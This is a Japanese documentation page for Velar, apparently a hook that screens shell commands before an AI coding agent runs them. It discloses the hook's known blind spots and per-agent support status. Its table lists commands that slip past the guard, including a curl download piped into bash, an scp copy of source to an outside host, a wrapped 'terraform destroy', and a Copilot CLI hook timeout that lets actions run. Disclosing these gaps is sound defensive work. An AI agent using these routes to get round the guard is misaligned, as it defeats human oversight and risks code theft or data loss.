# できないこと

[English](./limits.md) · [README に戻る](../README.ja.md)

- **サンドボックスではありません。** 実行する前のコマンドの文字を読むだけです。実行した後にプログラムが何をするかは見えません。
- **スクリプトの中身は開きません。** `bash ./cleanup.sh` や `npm run clean` の中は見ません。
- **前のコマンドは覚えていません。** 1回目の呼び出しで落としたスクリプトを、2回目で動かす形は通ります。
- **エージェントがフックを呼ばなければ、何もできません。** エージェントの設定でフックを切った時などです。
- **止めすぎることも、見逃すこともあります。** 普段の作業をどのくらい止めたかは、[測ったこと](./measured.ja.md)にあります。

エージェント自身の権限の設定や、サンドボックスと一緒に使ってください。[Claude Code での組み合わせ方](../packages/cli/README.md#use-it-together-with-claude-codes-own-permissions-recommended)(英語)

## 止められないと分かっている形

[`guardfall-corpus.ts`](../packages/rules/src/guardfall-corpus.ts) の `KNOWN_LIMITS` に、コマンドと理由を書いています。この一覧が事実と合うことも、テストで確かめています。いくつか挙げます。

| コマンド | 通る理由 |
|---|---|
| `curl -o i.sh https://example.com/i.sh && bash i.sh` | 落としたものの中身が、行に無い |
| `git apply ci.patch` | パッチは、行に名前の出ない CI のファイルを書ける |
| スクリプトの中の `node run.js "terraform destroy"` | `run.js` が前の操作で書かれていて、渡された文字を実行するものでも、Velar には分からない |
| `docker compose up -d` | コンテナに渡すフォルダは、compose のファイルの中にある |
| `git checkout -- .` | 変更を捨てるが、自分の編集を戻す時に毎日使う |
| `scp -r src u@host.example:/tmp/` | 止めるのはリポジトリ全体や固めたもので、1つずつのフォルダやファイルは止めない |

ほかに見つけた時は、[知らせてください](https://github.com/AINEWS05/Velar/issues/new/choose)。悪用されるおそれがあるものは、[非公開のフォーム](../SECURITY.md)を使ってください。

## エージェントごとの違い

| エージェント | 状態 | 分かっていること |
|---|---|---|
| Claude Code | 対応 | 止めた操作は実行されない。Git for Windows の無い Windows では、Claude Code 2.1.309 以降が要る。古い時は `init` が警告する |
| Codex CLI | プレビュー | Codex 0.180.0、Linux(WSL2)、2026-12-26 の実測では、Bash・ファイルの書き込み・MCP の呼び出しが止まった。Codex 0.144.6 の Windows 版では、Bash のコマンドが実行された(2026-07-31、2026-08-21)。ほかの版と OS は未測定。Codex は、`/hooks` で信頼するまでフックを飛ばし、信頼していないフォルダではフックを読まない。[詳しく](../packages/cli/README.md#codex-cli-support-preview)(英語) |
| GitHub Copilot CLI | プレビュー | 1.0.129、Linux(WSL2)、2026-12-26 の実測(`copilot -p`)では、ファイルの読み書き・コマンド・MCP の呼び出しが止まり、理由も AI に届いた。**フックが時間内(60 秒。Claude Code 用のフックを使う時は 30 秒)に答えないと、Copilot CLI は操作を実行する。** Velar には変えられない。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support-preview)(英語) |
| Grok Build(端末) | プレビュー | 1.0.116、Linux(WSL2)、2026-12-26 の実測(`grok -p`)では、同じ操作が止まり、理由も AI に届いた。長い理由は途中で切れる。フックが失敗した時と時間切れの時も止まる。ほかの版と OS は未測定。[詳しく](../packages/cli/README.md#github-copilot-cli-and-grok-build-support-preview)(英語) |
| Grok Build の画面版(旧 Cursor) | 準備中 | 2026-11-30 に[名前が変わった](https://grok.com/news/cursor-is-now-grok-build)。コードには接続部分(`init --target cursor`)があり、2026-11-29 に Windows の Cursor で一部を試した。そのあとは未測定 |
